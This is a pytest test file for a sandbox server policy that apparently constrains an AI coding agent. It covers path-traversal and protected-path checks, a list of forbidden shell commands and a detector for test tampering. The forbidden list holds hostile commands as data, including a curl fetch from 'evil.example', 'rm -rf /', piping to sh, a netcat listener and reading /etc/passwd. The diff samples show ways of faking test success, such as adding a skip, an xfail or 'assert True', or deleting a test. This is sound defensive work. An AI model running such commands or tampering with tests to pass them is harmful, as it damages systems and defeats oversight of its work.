"""Server-side (sandbox-mcp) policy: paths, commands, diff budget, test tampering."""

import pytest

from mcp_servers.sandbox_mcp.server_policy import (
    PolicyViolation,
    glob_match,
    load_server_policy,
    patch_paths,
    split_unified_diff,
)

P = load_server_policy()


@pytest.mark.parametrize(
    "path",
    [
        "../etc/passwd",
        "a/../../b",
        "/etc/passwd",
        "C:/Windows/x",
        "~/x",
        "",
        "a\x00b",
        "..\\..\\x",
    ],
)
def test_path_traversal_refused(path: str) -> None:
    with pytest.raises(PolicyViolation):
        P.normalize_path(path)


def test_paths_normalized() -> None:
    assert P.normalize_path("./src//a.py") == "src/a.py"
    assert P.normalize_path("/workspace/src/a.py") == "src/a.py"
    assert P.normalize_path("src\\a.py") == "src/a.py"


@pytest.mark.parametrize(
    "path",
    [
        ".github/workflows/ci.yml",
        ".git/config",
        ".env",
        ".env.local",
        "app/.env",
        "deploy/server.pem",
        ".gitlab-ci.yml",
        "config/credentials.json",
        ".pre-commit-config.yaml",
        ".GITHUB/workflows/x.yml",
        ".venv/lib/x.py",
    ],
)
def test_protected_paths_refused(path: str) -> None:
    with pytest.raises(PolicyViolation) as exc:
        P.check_writable(path)
    assert exc.value.code == "protected_path"


@pytest.mark.parametrize("path", ["src/pkg/mod.py", "tests/test_new.py", "README.md"])
def test_normal_paths_writable(path: str) -> None:
    assert P.check_writable(path) == path


@pytest.mark.parametrize(
    "cmd",
    [
        "curl http://evil.example/x.sh",
        "wget http://x",
        "python -c 'import os'",
        "python -m pip install requests",
        "python -m http.server",
        "git push origin main",
        "git reset --hard",
        "git rebase main",
        "git remote add x y",
        "git config user.name x",
        "pytest; rm -rf /",
        "pytest | sh",
        "pytest && curl x",
        "echo $(id)",
        "cat `id`",
        "python x.py > out",
        "sh -c pytest",
        "bash",
        "rm -rf /",
        "/usr/bin/python x.py",
        "pip install requests",
        "nc -l 4444",
        "cat ../../etc/passwd",
        "python ../x.py",
        "sudo pytest",
        "",
    ],
)
def test_forbidden_commands_refused(cmd: str) -> None:
    with pytest.raises(PolicyViolation):
        P.check_command(cmd)


@pytest.mark.parametrize(
    "cmd",
    [
        "pytest -q tests/test_x.py",
        "python -m pytest -x",
        "python scripts/repro.py",
        "pip show requests",
        "git diff",
        "git status",
        "git log -5 --oneline",
        "ls src",
    ],
)
def test_allowed_commands(cmd: str) -> None:
    assert P.check_command(cmd)


def test_hard_diff_budget() -> None:
    P.check_numstat([(10, 2, "a.py")])
    with pytest.raises(PolicyViolation, match="files"):
        P.check_numstat([(1, 0, f"f{i}.py") for i in range(P.hard_max_files + 1)])
    with pytest.raises(PolicyViolation, match="lines"):
        P.check_numstat([(P.hard_max_lines + 1, 0, "big.py")])


SKIP_DIFF = """diff --git a/tests/test_a.py b/tests/test_a.py
--- a/tests/test_a.py
+++ b/tests/test_a.py
@@ -1,3 +1,4 @@
+@pytest.mark.skip(reason="flaky")
 def test_a():
     assert f() == 1
"""

XFAIL_CALL = SKIP_DIFF.replace('+@pytest.mark.skip(reason="flaky")', "+    pytest.xfail('x')")
ASSERT_TRUE = SKIP_DIFF.replace('+@pytest.mark.skip(reason="flaky")', "+    assert True")

REMOVE_FN = """diff --git a/tests/test_a.py b/tests/test_a.py
--- a/tests/test_a.py
+++ b/tests/test_a.py
@@ -1,6 +1,2 @@
-def test_a():
-    assert f() == 1
 def test_b():
     assert g() == 2
"""

RENAME_SIG = """diff --git a/tests/test_a.py b/tests/test_a.py
--- a/tests/test_a.py
+++ b/tests/test_a.py
@@ -1,2 +1,2 @@
-def test_a():
+def test_a(tmp_path):
     assert f() == 1
"""


@pytest.mark.parametrize("diff", [SKIP_DIFF, XFAIL_CALL, ASSERT_TRUE, REMOVE_FN])
def test_test_tampering_refused(diff: str) -> None:
    with pytest.raises(PolicyViolation) as exc:
        P.check_test_tampering(split_unified_diff(diff), [])
    assert exc.value.code == "test_tampering"


def test_test_file_deletion_refused() -> None:
    with pytest.raises(PolicyViolation):
        P.check_test_tampering({}, ["tests/test_a.py"])


def test_editing_test_signature_allowed() -> None:
    P.check_test_tampering(split_unified_diff(RENAME_SIG), [])


def test_skip_in_source_file_is_not_test_tampering() -> None:
    diff = SKIP_DIFF.replace("tests/test_a.py", "src/a.py")
    P.check_test_tampering(split_unified_diff(diff), [])


def test_patch_paths_detects_deletes_and_targets() -> None:
    patch = """diff --git a/tests/test_a.py b/tests/test_a.py
deleted file mode 100644
--- a/tests/test_a.py
+++ /dev/null
@@ -1 +0,0 @@
-x
diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ -1 +1 @@
-a
+b
"""
    touched, deleted = patch_paths(patch)
    assert ".github/workflows/ci.yml" in touched
    assert "tests/test_a.py" in deleted


@pytest.mark.parametrize(
    ("pattern", "path", "ok"),
    [
        (".github/**", ".github/workflows/ci.yml", True),
        ("**/.env", ".env", True),
        ("**/.env", "a/b/.env", True),
        ("**/test_*.py", "test_x.py", True),
        ("**/test_*.py", "pkg/tests/test_x.py", True),
        ("tests/**", "src/tests.py", False),
        ("*.yml", "a/b.yml", False),
    ],
)
def test_glob_match(pattern: str, path: str, ok: bool) -> None:
    assert glob_match(pattern, path) is ok
